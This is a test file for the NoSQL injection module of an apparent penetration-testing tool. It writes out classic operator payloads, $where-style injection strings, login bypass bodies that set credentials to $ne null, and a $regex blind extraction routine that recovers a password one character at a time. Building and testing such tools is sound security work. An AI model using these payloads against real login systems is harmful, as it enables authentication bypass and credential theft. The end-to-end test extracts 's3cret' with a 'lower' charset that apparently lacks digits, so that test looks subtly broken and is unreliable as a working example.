#------------------------------------------------------------------------------
# Wyrm — tests/test_nosql.py
# Copyright (c) 2023-present ByKh R&D Group. Licensed under the MIT License (see LICENSE).
# Authors: Kim, Oda, Kwan, Naly
#------------------------------------------------------------------------------
"""NoSQL injection: JSON editing, operator injection, auth bypass, $regex blind extraction, oracle."""
import json

from wyrm.security import nosql

LOGIN = '{"username": "admin", "password": "guess"}'


def test_is_json_by_type_and_shape():
    assert nosql.is_json({"Content-Type": "application/json"}, '{"a":1}') is True
    assert nosql.is_json({}, '{"a": 1}') is True
    assert nosql.is_json({}, "[1,2,3]") is True
    assert nosql.is_json({}, "not json") is False
    assert nosql.is_json({}, "") is False
    assert nosql.is_json({}, None) is False


def test_parse_fields_lists_scalar_top_level_keys():
    fields = nosql.parse_fields('{"username":"a","password":"b","n":3,"flag":true,"obj":{"x":1}}')
    assert "username" in fields and "password" in fields and "n" in fields
    assert "flag" not in fields   # bool excluded
    assert "obj" not in fields    # nested object excluded
    assert nosql.parse_fields("[1,2]") == []


def test_set_field_injects_operator_object_as_real_json():
    out = nosql.set_field(LOGIN, "password", {"$ne": None})
    obj = json.loads(out)
    assert obj["password"] == {"$ne": None}
    assert obj["username"] == "admin"   # other fields preserved
    assert nosql.set_field("not json", "x", 1) is None


def test_operator_payloads_cover_the_classics():
    labels = [p["label"] for p in nosql.operator_payloads()]
    assert "$ne null" in labels and '$gt ""' in labels and "$regex .*" in labels
    ne = next(p for p in nosql.operator_payloads() if p["label"] == "$ne null")
    assert ne["op"] == {"$ne": None} and ne["note"]


def test_string_payloads_have_where_and_concat_variants():
    ps = nosql.string_payloads("x")
    assert any("'1'=='1" in p["payload"] for p in ps)
    assert any("return true" in p["payload"] for p in ps)


def test_authbypass_bodies_build_login_bypasses():
    bodies = nosql.authbypass_bodies(LOGIN, "username", "password", username="admin")
    labels = [b["label"] for b in bodies]
    assert "password $ne null" in labels
    assert "both $ne null" in labels
    ne = next(b for b in bodies if b["label"] == "password $ne null")
    obj = json.loads(ne["body"])
    assert obj["username"] == "admin" and obj["password"] == {"$ne": None}
    both = next(b for b in bodies if b["label"] == "both $ne null")
    assert json.loads(both["body"])["username"] == {"$ne": None}


def test_regex_patterns_anchor_and_escape():
    assert nosql.prefix_pattern("ab", "c") == "^abc"
    # a regex metacharacter in the secret is escaped so it matches literally
    assert nosql.prefix_pattern("a.", "$") == "^a\\.\\$"
    assert nosql.exact_pattern("abc") == "^abc$"


def test_regex_body_sets_operator_with_options():
    b = nosql.regex_body(LOGIN, "password", "^a", case_insensitive=True)
    obj = json.loads(b)
    assert obj["password"] == {"$regex": "^a", "$options": "i"}


def test_extraction_step_builds_one_probe_per_char():
    step = nosql.extraction_step(LOGIN, "password", "pa", "abc")
    assert [s["char"] for s in step] == ["a", "b", "c"]
    assert step[0]["pattern"] == "^paa"
    assert json.loads(step[0]["body"])["password"] == {"$regex": "^paa"}


def test_charsets_available():
    assert "a" in nosql.charset("alnum") and " " not in nosql.charset("alnum")
    assert " " in nosql.charset("printable")
    assert set(nosql.charset("hex")) == set("0123456789abcdef")


def test_is_true_oracle_marker_and_differential():
    # marker oracle
    assert nosql.is_true({}, {"text": "Welcome back, admin"}, "Welcome") is True
    assert nosql.is_true({}, {"text": "Invalid credentials"}, "Welcome") is False
    # status differential: baseline 401, test 200 -> true
    assert nosql.is_true({"status": 401, "text": "no"}, {"status": 200, "text": "no"}) is True
    # length differential
    assert nosql.is_true({"status": 200, "text": "x" * 100}, {"status": 200, "text": "x" * 400}) is True
    assert nosql.is_true({"status": 200, "text": "x" * 100}, {"status": 200, "text": "x" * 100}) is False


def test_verdicts():
    assert nosql.verdict_operator(True)["confirmed"] is True
    assert "confirmed" in nosql.verdict_operator(True)["detail"].lower()
    assert nosql.verdict_operator(False)["confirmed"] is False
    assert nosql.verdict_bypass(True)["confirmed"] is True
    assert nosql.verdict_bypass(False)["confirmed"] is False


def test_end_to_end_blind_extraction_recovers_a_secret():
    # Simulate a backend whose $regex oracle leaks the password "s3cret" char by char.
    SECRET = "s3cret"

    def oracle(pattern):
        # strip the leading ^, unescape for comparison (test secret has no metachars besides digits)
        import re as _re
        return bool(_re.match(pattern, SECRET))

    recovered = ""
    cs = nosql.charset("lower")
    for _ in range(len(SECRET)):
        step = nosql.extraction_step(LOGIN, "password", recovered, cs)
        hit = next((s for s in step if oracle(s["pattern"])), None)
        assert hit is not None
        recovered += hit["char"]
    assert recovered == SECRET
    # the exact-match terminator confirms we have the whole value
    import re as _re
    assert _re.match(nosql.exact_pattern(recovered), SECRET)
